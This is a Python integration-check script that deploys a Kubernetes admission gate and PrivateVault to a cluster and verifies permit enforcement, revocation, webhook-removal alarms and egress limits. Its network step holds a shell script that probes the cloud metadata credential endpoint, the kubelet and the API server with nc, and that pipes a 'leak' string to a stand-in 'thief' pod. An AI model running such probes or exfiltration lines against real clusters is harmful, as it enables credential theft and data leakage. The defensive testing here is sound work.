"""The workload gate on a cluster that somebody else runs: GKE, EKS or any other.

    uv run python -m proof.workload_gate.cloud --context CONTEXT

``cloud.sh`` makes a cluster for it and deletes it again. This part needs only
kubectl and helm, as cluster administrator. It installs the released image with
the chart, runs PrivateVault itself inside the cluster, attacks both, and takes
everything out again. It works in namespaces of its own and stops when they are
already there. Do not point it at a cluster that you need: a governed namespace
and a webhook are set up for the time of the check.

What happens on the nodes cannot be seen from here. "Stopped" is what Kubernetes
says. ``prove.py`` looks at the processes themselves, on a cluster of its own.
"""

from __future__ import annotations

import argparse
import hashlib
import ipaddress
import json
import os
import re
import subprocess
import sys
import tempfile
import threading
import time
from collections.abc import Callable, Iterable, Iterator
from contextlib import ExitStack, contextmanager
from datetime import UTC, datetime
from pathlib import Path
from typing import Any

import yaml

from agent_dna.workload.job import job_manifest
from agent_dna.workload.network import NetworkRules
from tools.init_workload_gate import certificate

from .network import SERVE, UDP
from .privatevault import AGENT, CLUSTER, RECEIVER, ROOT, PrivateVault, free_port

CHART = ROOT / "deploy/helm/privatevault-workload-gate"
GATE, JOBS, AGENTS, OUTSIDE, VAULT = NAMESPACES = tuple(
    f"pv-check-{name}" for name in ("gate", "jobs", "agents", "outside", "vault")
)
RELEASE, NAME = "pv", "pv-workload-gate"
USER = f"system:serviceaccount:{AGENTS}:research"
PERMIT_SECONDS = 180
GOVERNED = "privatevault.io/governed"

# Two addresses on the internet that answer on 443. The permit names the first.
APPROVED, OTHER = ("one.one.one.one", "1.1.1.1"), ("dns.quad9.net", "9.9.9.9")
METADATA = "169.254.169.254"  # where clouds give out credentials
NOWHERE = "192.0.2.1"  # nobody has it, so a Pod that "reaches" it cannot tell

PLUGINS = {
    "anetd": "GKE Dataplane V2 (Cilium)",
    "cilium": "Cilium",
    "calico-node": "Calico",
    "aws-node": "Amazon VPC CNI",
    "azure-npm": "Azure NPM",
}

ALARMS = """\
import http.server, json, ssl
class Receiver(http.server.BaseHTTPRequestHandler):
    def do_POST(self):
        body = self.rfile.read(int(self.headers["Content-Length"]))
        print("ALARM", json.loads(body)["text"], flush=True)
        self.send_response(204); self.end_headers()
    def log_message(self, *_): pass
server = http.server.ThreadingHTTPServer(("", 8443), Receiver)
tls = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
tls.minimum_version = ssl.TLSVersion.TLSv1_2
tls.load_cert_chain("/keys/tls.crt", "/keys/tls.key")
server.socket = tls.wrap_socket(server.socket, server_side=True)
server.serve_forever()"""

SUSPEND = """\
import sys
from agent_dna.sqlite_store import SQLiteDecisionStore
store = SQLiteDecisionStore("/data/pv.db")
store.suspend(sys.argv[1], sys.argv[2], reason="check", suspended_by="operator",
              suspended_at=sys.argv[3])"""

EXPORT = """\
import hashlib, json, sqlite3, sys
db = sqlite3.connect(f"file:/data/{sys.argv[1]}.db?mode=ro", uri=True)
rows = db.execute(f"SELECT {sys.argv[3]} FROM {sys.argv[2]} ORDER BY sequence")
text = "".join(json.dumps(json.loads(row[0])) + "\\n" for row in rows)
print(text + hashlib.sha256(text.encode()).hexdigest())"""


# ---------------------------------------------------------------- the cluster


def service_range(refusal: str) -> str:
    """Kubernetes names the range when it refuses an address outside it."""
    found = re.search(r"range of valid IPs is (\S+?)\.?(?:\s|$)", refusal)
    if not found:
        raise RuntimeError(f"no service range in: {refusal[:200]}")
    return str(ipaddress.ip_network(found[1]))


def free_address(network: str, used: Iterable[str]) -> str:
    """From the low part of the range, which Kubernetes hands out last."""
    taken = set(used)
    for number, address in enumerate(ipaddress.ip_network(network).hosts()):
        if number >= 10 and str(address) not in taken:
            return str(address)
    raise RuntimeError(f"no free address in {network}")


def image_values(image: str) -> dict[str, str]:
    name, _, digest = image.partition("@")
    if digest:
        return {"repository": name, "digest": digest}
    repository, _, tag = image.rpartition(":")
    if not repository or "/" in tag:
        raise ValueError("the image needs a tag or a digest")
    return {"repository": repository, "tag": tag}


def plugin(daemonsets: Iterable[dict[str, Any]]) -> str:
    """The network plugin, from what runs on every node."""
    found = []
    for item in daemonsets:
        known = PLUGINS.get(item["metadata"]["name"])
        if known:
            image = item["spec"]["template"]["spec"]["containers"][0]["image"]
            version = image.partition("@")[0].rpartition(":")[2]
            found.append(f"{known} {version}")
    return ", ".join(sorted(found)) or "not recognised"


class Kube:
    """kubectl, always with the context that was named."""

    def __init__(self, command: list[str], env: dict[str, str]) -> None:
        self.command, self.env = command, env

    def _run(
        self, args: tuple[str, ...], stdin: Any, timeout: int
    ) -> subprocess.CompletedProcess[str]:
        return subprocess.run(
            [*self.command, *args],
            input=None if stdin is None else json.dumps(stdin),
            capture_output=True,
            text=True,
            env=self.env,
            timeout=timeout,
        )

    def run(self, *args: str, stdin: Any = None, timeout: int = 240) -> tuple[int, str]:
        done = self._run(args, stdin, timeout)
        return done.returncode, (done.stdout + done.stderr).strip()

    def __call__(self, *args: str, stdin: Any = None) -> str:
        """What was asked for, without the remarks that kubectl makes beside it."""
        done = self._run(args, stdin, 240)
        if done.returncode:
            raise RuntimeError(f"kubectl {' '.join(args)}: {done.stdout}{done.stderr}")
        return done.stdout.strip()

    def get(self, *args: str) -> dict[str, Any]:
        return dict(json.loads(self("get", *args, "-o", "json")))

    def apply(self, *documents: dict[str, Any]) -> None:
        self(
            "apply",
            "-f",
            "-",
            stdin={"apiVersion": "v1", "kind": "List"} | {"items": documents},
        )


# --------------------------------------------------------- what runs inside it


def pod(
    name: str, namespace: str, image: str, command: list[str], **spec: Any
) -> dict[str, Any]:
    main = {"name": "main", "image": image, "command": command}
    main |= spec.pop("main", {})
    return {
        "apiVersion": "v1",
        "kind": "Pod",
        "metadata": {"name": name, "namespace": namespace, "labels": {"app": name}},
        "spec": {
            "restartPolicy": "Never",
            "terminationGracePeriodSeconds": 1,
            "containers": [main],
        }
        | spec,
    }


def service(name: str, namespace: str, port: int, target: int) -> dict[str, Any]:
    ports = [{"port": port, "targetPort": target}]
    return {
        "apiVersion": "v1",
        "kind": "Service",
        "metadata": {"name": name, "namespace": namespace},
        "spec": {"selector": {"app": name}, "ports": ports},
    }


def secret(name: str, namespace: str, files: dict[str, bytes]) -> dict[str, Any]:
    import base64

    return {
        "apiVersion": "v1",
        "kind": "Secret",
        "metadata": {"name": name, "namespace": namespace},
        "data": {k: base64.b64encode(v).decode() for k, v in files.items()},
    }


class Vault(PrivateVault):
    """The PrivateVault API inside the cluster, reached through kubectl."""

    def __init__(self, folder: Path, kube: Kube, image: str) -> None:
        super().__init__(folder)
        self.kube, self.image = kube, image

    def deploy(self) -> None:
        names = (
            "issuer.key",
            "trust.json",
            "approvers.json",
            "grants.json",
            "keys.json",
        )
        files = {name: (self.folder / name).read_bytes() for name in names}
        env = {
            "PV_DB_PATH": "/data/pv.db",
            "PV_API_KEYS_FILE": "/keys/keys.json",
            "PV_EXECUTION_SIGNER_KEY": "/keys/issuer.key",
            "PV_TRUST_BUNDLE": "/keys/trust.json",
            "PV_APPROVER_TRUST_BUNDLE": "/keys/approvers.json",
            "PV_GRANTS_FILE": "/keys/grants.json",
            "PV_AUTHORIZATION_TTL_SECONDS": str(PERMIT_SECONDS),
        }
        # The old name: this image can be a release before v0.7.
        command = ["uvicorn", "api.server:app", "--host", "0.0.0.0", "--port", "8000"]  # noqa: S104
        self.kube.apply(
            secret("privatevault", VAULT, files),
            service("privatevault", VAULT, 8000, 8000),
            pod(
                "privatevault",
                VAULT,
                self.image,
                command,
                main={
                    "env": [{"name": k, "value": v} for k, v in env.items()],
                    "readinessProbe": {"httpGet": {"path": "/health", "port": 8000}},
                    "volumeMounts": [
                        {"name": "keys", "mountPath": "/keys"},
                        {"name": "data", "mountPath": "/data"},
                    ],
                },
                securityContext={"fsGroup": 10001},
                nodeSelector={"kubernetes.io/arch": "amd64"},
                volumes=[
                    {
                        "name": "keys",
                        "secret": {"secretName": "privatevault", "defaultMode": 0o440},
                    },
                    {"name": "data", "emptyDir": {}},
                ],
            ),
        )
        self.kube(
            "wait",
            "pod/privatevault",
            "-n",
            VAULT,
            "--for=condition=Ready",
            "--timeout=180s",
        )

    @contextmanager
    def reached(self) -> Iterator[None]:
        """A tunnel for as long as the check runs, opened again when it breaks."""
        self.port, stop = free_port(), threading.Event()
        tunnel = ["port-forward", "-n", VAULT, "pod/privatevault", f"{self.port}:8000"]
        running: list[subprocess.Popen[bytes]] = []

        def hold() -> None:
            while not stop.is_set():
                out = subprocess.DEVNULL
                running[:] = [
                    subprocess.Popen(
                        [*self.kube.command, *tunnel],
                        stdout=out,
                        stderr=out,
                        env=self.kube.env,
                    )
                ]
                running[0].wait()
                time.sleep(0.5)

        thread = threading.Thread(target=hold, daemon=True)
        thread.start()
        try:
            for _ in range(60):
                try:
                    self._post("/v1/decide", AGENT, {})
                    break
                except OSError:
                    time.sleep(0.5)
            yield
        finally:
            stop.set()
            for process in running:
                process.terminate()
            thread.join(timeout=10)

    def suspend(self, kind: str, identifier: str) -> None:
        now = datetime.now(UTC).strftime("%Y-%m-%dT%H:%M:%SZ")
        inside = ("exec", "-n", VAULT, "privatevault", "--", "python", "-c")
        self.kube(*inside, SUSPEND, kind, identifier, now)


# ------------------------------------------------------------------- the check


def until(done: Callable[[], Any], seconds: float) -> float | None:
    """How long it took, or nothing when it did not happen."""
    began = time.monotonic()
    while time.monotonic() - began < seconds:
        if done():
            return time.monotonic() - began
        time.sleep(1)
    return None


class Check:
    def __init__(
        self, kube: Kube, helm: list[str], folder: Path, args: argparse.Namespace
    ) -> None:
        self.kube, self.helm, self.folder, self.args = kube, helm, folder, args
        self.checks: list[dict[str, Any]] = []
        self.limits: list[str] = []
        self.vault = Vault(folder / "vault", kube, args.image)

    # ------------------------------------------------------------- output

    def title(self, text: str) -> None:
        print(f"\n{text}", flush=True)

    def check(self, what: str, good: bool, seen: str) -> None:
        seen = " ".join(seen.split())[:220]
        self.checks.append({"check": what, "passed": bool(good), "seen": seen})
        print(f"  {'ok  ' if good else 'FAIL'} {what}\n         {seen}", flush=True)

    def limit(self, text: str) -> None:
        self.limits.append(text)
        print(f"  note {text}", flush=True)

    # ------------------------------------------------------------- set-up

    def facts(self) -> dict[str, Any]:
        version = json.loads(self.kube("version", "-o", "json"))["serverVersion"]
        if (int(version["major"]), int(re.sub(r"\D", "", version["minor"]))) < (1, 30):
            raise RuntimeError("the gate needs Kubernetes 1.30 or later")
        nodes = [node["status"]["nodeInfo"] for node in self.kube.get("nodes")["items"]]
        if not any(node["architecture"] == "amd64" for node in nodes):
            raise RuntimeError("the image needs an x86-64 node, and there is none")
        daemonsets = self.kube.get("daemonsets", "-A")["items"]
        return {
            "kubernetes": version["gitVersion"],
            "network plugin": plugin(daemonsets),
            "nodes": len(nodes),
            "node systems": sorted(
                {f"{n['osImage']}, {n['containerRuntimeVersion']}" for n in nodes}
            ),
            "image": self.args.image,
        }

    def nothing_there(self) -> None:
        names = {n["metadata"]["name"] for n in self.kube.get("namespaces")["items"]}
        if mine := names & set(NAMESPACES):
            raise RuntimeError(
                f"{sorted(mine)} exist. If they are left from an earlier check, "
                f"delete them: kubectl delete namespace {' '.join(sorted(mine))}"
            )
        if self.kube.run("get", "validatingwebhookconfiguration", NAME)[0] == 0:
            raise RuntimeError(f"there is a webhook {NAME} already")

    def storage(self) -> str:
        if self.args.storage_class:
            return str(self.args.storage_class)
        default = "storageclass.kubernetes.io/is-default-class"
        for item in self.kube.get("storageclasses")["items"]:
            if (item["metadata"].get("annotations") or {}).get(default) == "true":
                return ""
        raise RuntimeError("no default storage class: name one with --storage-class")

    def guard_image(self) -> str:
        """busybox by the digest that this cluster's registry gives for it."""
        if self.args.guard_image:
            return str(self.args.guard_image)
        name = "docker.io/library/busybox"
        self.kube.apply(pod("which", OUTSIDE, f"{name}:1.36", ["sleep", "60"]))
        self.kube(
            "wait",
            "pod/which",
            "-n",
            OUTSIDE,
            "--for=condition=Ready",
            "--timeout=180s",
        )
        status = self.kube.get("pod", "which", "-n", OUTSIDE)["status"]
        digest = status["containerStatuses"][0]["imageID"].rpartition("@")[2]
        if not re.fullmatch(r"sha256:[0-9a-f]{64}", digest):
            raise RuntimeError(
                "the cluster does not name the digest: use --guard-image"
            )
        return f"{name}@{digest}"

    def prepare(self) -> None:
        for namespace in NAMESPACES:
            self.kube("create", "namespace", namespace)
        # Pods are refused until Kubernetes has made this account in each of them.
        accounts = [("serviceaccount", "default", "-n", n) for n in NAMESPACES]
        until(lambda: all(self.kube.run("get", *a)[0] == 0 for a in accounts), 60)
        self.kube("label", "namespace", JOBS, f"{GOVERNED}=true")
        self.image = self.guard_image()
        self.vault.deploy()
        serve = ["sh", "-c", SERVE]
        ca, leaf, key = certificate([f"alarms.{OUTSIDE}.svc"], 30)
        mount = {"name": "keys", "mountPath": "/keys"}
        self.kube.apply(
            pod("store", OUTSIDE, self.image, serve),
            pod("thief", OUTSIDE, self.image, serve),
            secret("alarms", OUTSIDE, {"tls.crt": leaf, "tls.key": key}),
            service("alarms", OUTSIDE, 443, 8443),
            pod(
                "alarms",
                OUTSIDE,
                self.args.image,
                ["python", "-c", ALARMS],
                main={"volumeMounts": [mount]},
                securityContext={"fsGroup": 10001},
                nodeSelector={"kubernetes.io/arch": "amd64"},
                volumes=[
                    {
                        "name": "keys",
                        "secret": {"secretName": "alarms", "defaultMode": 0o440},
                    }
                ],
            ),
        )
        for name in ("store", "thief", "alarms"):
            self.kube(
                "wait",
                f"pod/{name}",
                "-n",
                OUTSIDE,
                "--for=condition=Ready",
                "--timeout=180s",
            )
        self.store, self.thief = (
            self.kube.get("pod", name, "-n", OUTSIDE)["status"]["podIP"]
            for name in ("store", "thief")
        )
        self._agent()
        self._values(ca)

    def _agent(self) -> None:
        """It gets as much as a namespace can give."""
        self.kube("create", "serviceaccount", "research", "-n", AGENTS)
        who = ("--clusterrole=admin", f"--serviceaccount={AGENTS}:research")
        self.kube("create", "rolebinding", "agent-admin", *who, "-n", JOBS)
        token = self.kube("create", "token", "research", "-n", AGENTS, "--duration=2h")
        config = json.loads(
            self.kube("config", "view", "--raw", "--minify", "-o", "json")
        )
        cluster = config["clusters"][0]
        mine = {
            "apiVersion": "v1",
            "kind": "Config",
            "current-context": "agent",
            "clusters": [cluster],
            "users": [{"name": "agent", "user": {"token": token}}],
            "contexts": [
                {
                    "name": "agent",
                    "context": {"cluster": cluster["name"], "user": "agent"},
                }
            ],
        }
        path = self.folder / "agent.json"
        path.write_text(json.dumps(mine))
        path.chmod(0o600)
        kubectl = [part for part in self.kube.command[:2] if not part.startswith("-")]
        self.agent = Kube([*kubectl, "--kubeconfig", str(path)], self.kube.env)

    def _values(self, alarm_ca: bytes) -> None:
        outside = ("--tcp=1", "--clusterip=1.1.1.1", "--dry-run=server")
        refusal = self.kube.run("create", "service", "clusterip", "x", *outside)[1]
        services = service_range(refusal)
        used = [
            s["spec"].get("clusterIP", "")
            for s in self.kube.get("services", "-A")["items"]
        ]
        self.api = self.kube.get("service", "kubernetes", "-n", "default")["spec"][
            "clusterIP"
        ]
        nodes = [
            address["address"]
            for node in self.kube.get("nodes")["items"]
            for address in node["status"]["addresses"]
            if address["type"] == "InternalIP"
        ]
        self.node = nodes[0]
        network = {
            "guardImage": self.image,
            "canaryIP": free_address(services, used),
            "moreCanaries": [{"ip": self.api, "port": 443}],
            "never": [services, *(f"{ip}/32" for ip in nodes if ":" not in ip)],
        }
        canaries = [{"ip": network["canaryIP"], "port": 8080}, *network["moreCanaries"]]
        self.guard = NetworkRules.from_settings(
            {"guard_image": self.image, "canaries": canaries, "never": network["never"]}
        ).guard
        files = {"trust.json": json.dumps(self.vault.bundle).encode()}
        files |= {
            "feed.key": self.vault.feed_key["key"].encode(),
            "alarm-ca.pem": alarm_ca,
        }
        for name, content in files.items():
            (self.folder / name).write_bytes(content)
        subprocess.run(
            [sys.executable, str(ROOT / "tools/init_workload_gate.py")]
            + ["--out", str(self.folder / "keys"), "--namespace", GATE]
            + ["--trust-bundle", str(self.folder / "trust.json")]
            + ["--revocations-key-file", str(self.folder / "feed.key")]
            + ["--alarm-key-file", str(self.folder / "feed.key")]
            + ["--alarm-ca-file", str(self.folder / "alarm-ca.pem")],
            check=True,
            capture_output=True,
        )
        values = {
            "image": image_values(self.args.image),
            "governedNamespaces": [JOBS],
            "agents": [
                {
                    "name": AGENT,
                    "users": [USER],
                    "budget": {"period": "check", "core_seconds": 600},
                }
            ],
            "receiver": {"id": RECEIVER, "destination": CLUSTER},
            "privatevault": {
                "revocationsUrl": f"http://privatevault.{VAULT}.svc:8000/v1/revocations"
            },
            "network": network,
            "alarm": {"url": f"https://alarms.{OUTSIDE}.svc/", "privateCA": True},
            "persistence": {"storageClass": self.storage()},
            "port": self.args.port,
        }
        (self.folder / "values.yaml").write_text(yaml.safe_dump(values))
        self.kube("apply", "-f", str(self.folder / "keys/secret.yaml"))

    def _helm(self, *args: str) -> tuple[int, str]:
        done = subprocess.run(
            [*self.helm, "-n", GATE, *args],
            capture_output=True,
            text=True,
            env=self.kube.env,
        )
        return done.returncode, done.stdout + done.stderr

    def install(self) -> None:
        files = [
            str(self.folder / name) for name in ("keys/values.yaml", "values.yaml")
        ]
        code, text = self._helm(
            *(
                "upgrade",
                "--install",
                RELEASE,
                str(CHART),
                "-f",
                files[0],
                "-f",
                files[1],
            ),
            *("--wait", "--timeout=5m"),
        )
        if code:
            _, state = self.kube.run("get", "pods,pvc,events", "-n", GATE)
            raise RuntimeError(f"helm: {text}\n{state}")

    # ------------------------------------------------------------ helpers

    def in_place(self) -> tuple[bool, str]:
        said = self._helm("test", RELEASE, "--logs", "--timeout=2m")[1]
        lines = [ln for ln in said.splitlines() if "PLACE" in ln or "PROBLEM" in ln]
        return "IN PLACE" in lines, " ".join(lines) or said[-200:]

    def alarms(self) -> list[str]:
        said = self.kube("logs", "alarms", "-n", OUTSIDE).splitlines()
        return [
            line.removeprefix("ALARM ") for line in said if line.startswith("ALARM ")
        ]

    def job(self, name: str, script: str, **changes: Any) -> dict[str, Any]:
        return {
            "namespace": JOBS,
            "name": name,
            "image": self.image,
            "command": ["sh", "-c", script],
            "parallelism": 1,
            "cpu_millis": 50,
            "memory_mib": 32,
            "gpus": 0,
            "egress": [],
            "deadline_seconds": 120,
            "max_runtime_seconds": 600,
        } | changes

    def approved(self, p: dict[str, Any]) -> tuple[str, str]:
        status, permit_id, permit = self.vault.ask(p)
        if permit_id is None or permit is None:
            raise RuntimeError(f"PrivateVault did not allow it: {status}")
        return permit_id, permit

    def launch(self, p: dict[str, Any], permit: str | None) -> tuple[int, str]:
        manifest = job_manifest(p, guard=self.guard, permit=permit)
        return self.agent.run("create", "-f", "-", stdin=manifest)

    def refused(self, what: str, answer: tuple[int, str], reason: str) -> None:
        code, text = answer
        said = text.split("PrivateVault refused: ")[-1]
        good = code != 0 and "PrivateVault refused" in text and reason in text
        self.check(what, good, said)

    def phase(self, name: str) -> str:
        """Of the Job's Pod, or nothing when there is none."""
        which = ("pods", "-n", JOBS, "-l", f"batch.kubernetes.io/job-name={name}")
        found = self.kube.get(*which)["items"]
        return str(found[0]["status"].get("phase", "")) if found else ""

    # ------------------------------------------------------------ the steps

    def without_a_permit(self) -> None:
        self.title("The agent is admin of the namespace. It tries without a permit.")
        run = ("-n", JOBS, f"--image={self.image}")
        for what, args in (
            ("a Job", ("create", "job", "x", *run, "--", "sleep", "60")),
            ("a Pod", ("run", "x", *run, "--", "sleep", "60")),
            ("a Deployment", ("create", "deployment", "x", *run)),
        ):
            self.refused(what, self.agent.run(*args), "PERMIT_MISSING")

    def with_a_permit(self) -> None:
        self.title("A person approves one exact Job.")
        p = self.job("train", "trap '' TERM; while true; do sleep 1; done")
        permit_id, permit = self.approved(p)
        other = p | {"command": ["sh", "-c", "steal"]}
        self.refused("another command", self.launch(other, permit), "WIRE_MISMATCH")
        self.refused("50 copies", self.launch(p | {"parallelism": 50}, permit), "WIRE")
        code, text = self.launch(p, permit)
        again = self.launch(p, permit)
        ran = until(lambda: self.phase("train") == "Running", 100)
        self.refused("the same permit again", again, "PERMIT_CONSUMED")
        if ran is None:
            why = self.ends().get("train", "nothing in the gate's record")
            self.check("the approved one runs", False, f"{text}, ended: {why}")
            if why == "NETWORK_OPEN":
                why += ". Nothing enforces network policies here, so the gate lets"
                why += " no program begin. Switch enforcement on in this cluster"
            raise RuntimeError(
                f"no approved Job runs, so the rest shows nothing: {why}"
            )
        self.check("the approved one runs", True, f"{text}, after {ran:.0f} s")
        name = self.kube("get", "pods", "-n", JOBS, "-o", "name").splitlines()[0]
        shell = self.agent.run("exec", "-n", JOBS, name, "-c", "main", "--", "id")
        self.refused("a shell inside it", shell, "PERMIT_MISSING")
        self.vault.suspend("authorization", permit_id)
        gone = until(lambda: self.phase("train") not in ("Running", "Pending"), 90)
        self.check(
            "it is stopped when its permit is revoked",
            gone is not None,
            "still running" if gone is None else f"after {gone:.0f} s",
        )

    def _attempts(self, tag: str) -> str:
        """What a program tries that looks for a way out."""
        thief = self.thief
        return f"""\
t() {{ what=$1; shift
  if "$@" </dev/null >/dev/null 2>&1; then echo "$what=reached"; else echo "$what=blocked"; fi; }}
t {APPROVED[0]} nc -w 3 {APPROVED[1]} 443
t store wget -qO- -T 3 http://{self.store}:8080/control
t {OTHER[0]} nc -w 3 {OTHER[1]} 443
t another-pod wget -qO- -T 3 http://{thief}:8080/{tag}
t kubernetes-api nc -w 3 {self.api} 443
t kubelet nc -w 3 {self.node} 10250
t cloud-credentials nc -w 3 {METADATA} 80
t nowhere nc -w 3 {NOWHERE} 443
echo leak-{tag} | nc -u -w 1 {thief} {UDP[tag]}
echo finished"""

    def _found(self, *which: str) -> dict[str, str]:
        text = ""

        def finished() -> bool:
            nonlocal text
            text = self.kube.run("logs", *which, "-c", "main")[1]
            return "finished" in text

        until(finished, 110)
        return dict(ln.split("=", 1) for ln in text.splitlines() if "=" in ln)

    def _heard(self, tag: str) -> int:
        """By the server that no permit names."""
        web = self.kube("logs", "thief", "-n", OUTSIDE)
        cat = ("exec", "thief", "-n", OUTSIDE, "--", "cat", "/tmp/9053", "/tmp/9054")
        return sum(tag in line for line in (web + "\n" + self.kube(*cat)).splitlines())

    def network(self) -> None:
        self.title("An approved Job may reach two addresses. It tries others.")
        control = ["sh", "-c", self._attempts("control")]
        self.kube.apply(pod("control", OUTSIDE, self.image, control))
        open_to_all = self._found("control", "-n", OUTSIDE)
        self.check(
            "the attempts can tell open from closed",
            open_to_all.get("nowhere") == "blocked",
            f"from a Pod that nobody governs: {open_to_all}",
        )
        egress = [
            {"host": APPROVED[0], "ip": APPROVED[1], "port": 443},
            {"host": "store.example", "ip": self.store, "port": 8080},
        ]
        p = self.job("exfil", self._attempts("exfil"), egress=egress)
        code, text = self.launch(p, self.approved(p)[1])
        found = self._found("job/exfil", "-n", JOBS)
        self.check("it runs to its end", len(found) == 8, text if code else f"{found}")
        for name, where in (
            (APPROVED[0], "on the internet"),
            ("store", "in the cluster"),
        ):
            if open_to_all.get(name) != "reached":
                self.limit(f"no Pod reaches the approved address {where}: not tested")
            elif found.get(name) != "reached":
                self.limit(
                    f"the approved address {where} stays closed with this plugin"
                )
        self.check(
            "it reaches an address that its permit names",
            "reached" in (found.get(APPROVED[0]), found.get("store")),
            f"{APPROVED[0]} {found.get(APPROVED[0])}, a Pod {found.get('store')}",
        )
        for name in (
            OTHER[0],
            "another-pod",
            "kubernetes-api",
            "kubelet",
            "cloud-credentials",
        ):
            if open_to_all.get(name) == "reached":
                self.check(
                    f"not {name}", found.get(name) == "blocked", f"{found.get(name)}"
                )
            else:
                self.limit(f"{name} answers no Pod here, so this says nothing about it")
        heard, others = self._heard("exfil"), self._heard("control")
        self.check(
            "the server that no permit names heard nothing, over TCP and UDP",
            heard == 0 and others >= 2,
            f"{heard} from the Job, {others} from a Pod that nobody governs",
        )

    def bypassed(self) -> None:
        self.title("An administrator takes the webhook out.")
        before = len(self.alarms())
        self.kube("delete", "validatingwebhookconfiguration", NAME)
        told = until(lambda: "WEBHOOK_MISSING" in " ".join(self.alarms()[before:]), 60)
        self.check(
            "the operator is told", told is not None, f"after {told or 60:.0f} s"
        )
        self.agent.run(
            "run",
            "slipped-in",
            "-n",
            JOBS,
            f"--image={self.image}",
            "--",
            "sleep",
            "99",
        )
        there = ("get", "pod", "slipped-in", "-n", JOBS)
        gone = until(lambda: self.kube.run(*there)[0] != 0, 60)
        self.check(
            "a Pod that slips in is removed",
            gone is not None,
            f"after {gone or 60:.0f} s",
        )
        self.install()
        over = until(lambda: "on again" in self.alarms()[-1], 90)
        good, said = self.in_place()
        self.check(
            "the same helm command puts it back", over is not None and good, said
        )

    def gate_down(self) -> None:
        self.title("The gate is down.")
        self.kube("scale", f"deployment/{NAME}", "-n", GATE, "--replicas=0")
        which = ("pod", "-l", "app.kubernetes.io/component=gate", "-n", GATE)
        self.kube.run("wait", *which, "--for=delete", "--timeout=90s")
        p = self.job("late", "sleep 5")
        code, text = self.launch(p, self.approved(p)[1])
        self.check("nothing starts, not even with a permit", code != 0, text)
        self.kube("scale", f"deployment/{NAME}", "-n", GATE, "--replicas=1")
        self.kube(
            "rollout", "status", f"deployment/{NAME}", "-n", GATE, "--timeout=180s"
        )
        until(lambda: self.in_place()[0], 60)

    def exported(self, name: str) -> Path:
        """The gate's receipts or its records of workloads, from its volume."""
        table, column = {
            "receipts": ("receiver_receipts", "receipt_json"),
            "workloads": ("workload_records", "record"),
        }[name]
        inside = ("exec", "-n", GATE, f"deployment/{NAME}", "--", "python", "-c")
        path = self.folder / f"{name}.jsonl"
        for _ in range(5):  # a part of a long answer can get lost
            text = self.kube(*inside, EXPORT, name, table, column)
            rows = text[: text.rfind("\n") + 1]
            if text.endswith(hashlib.sha256(rows.encode()).hexdigest()):
                path.write_text(rows)
                return path
        raise RuntimeError(f"the gate's {name} do not arrive in one piece")

    def ends(self) -> dict[str, str]:
        """Which workloads ended, and why."""
        lines = self.exported("workloads").read_text().split("\n")
        records = [json.loads(line) for line in lines if line]
        return {r["name"]: r["reason"] for r in records if r["event"] == "STOPPED"}

    def evidence(self) -> None:
        self.title("The record is checked offline.")
        paths = [str(self.exported(name)) for name in ("receipts", "workloads")]
        key = (self.folder / "keys/receipt-key.txt").read_text().strip()
        done = subprocess.run(
            [sys.executable, "-I", str(ROOT / "tools/verify_workload_records.py")]
            + ["--receipts", paths[0], "--records", paths[1]]
            + ["--receiver-id", RECEIVER, "--receiver-key", key],
            capture_output=True,
            text=True,
        )
        said = (done.stdout + done.stderr).strip()
        print("".join(f"         {line}\n" for line in said.splitlines()), end="")
        self.check(
            "both chains verify, and say why each Job ended",
            done.returncode == 0 and "train: PERMIT_REVOKED" in said,
            said.splitlines()[-1],
        )

    def run(self) -> None:
        self.title("Setting up")
        self.prepare()
        began = time.monotonic()
        self.install()
        took = time.monotonic() - began
        self.title("The gate is installed with Helm.")
        good, said = self.in_place()
        self.check("helm test finds it in place", good, f"{took:.0f} s, {said}")
        time.sleep(5)
        self.check(
            "installing it raised no alarm", not self.alarms(), f"{self.alarms()}"
        )
        with self.vault.reached():
            self.without_a_permit()
            self.with_a_permit()
            self.network()
            self.bypassed()
            self.gate_down()
        self.evidence()

    def clean_up(self) -> None:
        """Volumes first of all: they cost money after the cluster is gone."""
        print("\nTaking everything out", flush=True)
        self._helm("uninstall", RELEASE, "--wait", "--timeout=2m")
        self.kube.run(
            "delete", "validatingwebhookconfiguration", NAME, "--ignore-not-found"
        )
        self.kube.run(
            "delete", "namespace", *NAMESPACES, "--ignore-not-found", "--timeout=200s"
        )

        def volumes() -> list[str]:
            claims = [
                (v["metadata"]["name"], v["spec"].get("claimRef") or {})
                for v in self.kube.get("pv")["items"]
            ]
            return [
                name for name, claim in claims if claim.get("namespace") in NAMESPACES
            ]

        if until(lambda: not volumes(), 120) is None:
            print(f"STILL THERE, and may cost money: volumes {volumes()}", flush=True)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    where = parser.add_mutually_exclusive_group(required=True)
    where.add_argument("--context", help="the kubectl context of the cluster")
    where.add_argument(
        "--k3s", type=Path, metavar="IMAGE.tar", help="try it here, on a k3s of its own"
    )
    parser.add_argument(
        "--network",
        choices=("k3s", "calico", "cilium"),
        default="k3s",
        help="with --k3s: what enforces network policies",
    )
    version = yaml.safe_load((CHART / "Chart.yaml").read_text())["appVersion"]
    parser.add_argument(
        "--image", default=f"ghcr.io/lola0786/privatevault-agent-dna:v{version}"
    )
    parser.add_argument(
        "--guard-image", help="with sh and nc, by digest; default busybox"
    )
    parser.add_argument("--storage-class", help="when the cluster has no default one")
    parser.add_argument(
        "--port",
        type=int,
        default=8443,
        help="of the gate; GKE lets 443 and 10250 through",
    )
    parser.add_argument("--helm", default="helm")
    parser.add_argument("--report", type=Path, help="write the result here, as JSON")
    parser.add_argument(
        "--keep", action="store_true", help="leave it all in the cluster"
    )
    args = parser.parse_args()
    env = dict(os.environ)
    with ExitStack() as stack:
        folder = Path(
            stack.enter_context(tempfile.TemporaryDirectory(prefix="pv-cloud-"))
        )
        if args.k3s:
            from .k3s import IMAGE, _plain_env, cluster, download

            env, downloads = _plain_env(), Path("/tmp/pv-k3s")  # noqa: S108
            download(downloads, args.network)
            k3s = stack.enter_context(
                cluster(
                    downloads,
                    folder / "k3s",
                    args.network,
                    gate_image=args.k3s,
                    helm=args.helm,
                )
            )
            config = str(k3s.kubeconfig)
            kubectl = [str(k3s.binary), "kubectl", "--kubeconfig", config]
            helm = [args.helm, "--kubeconfig", config]
            args.image, args.guard_image = "privatevault-agent-dna:ci", IMAGE
        else:
            kubectl = ["kubectl", "--context", args.context]
            helm = [args.helm, "--kube-context", args.context]
        kube = Kube(kubectl, env)
        check = Check(kube, helm, folder, args)
        facts = check.facts()
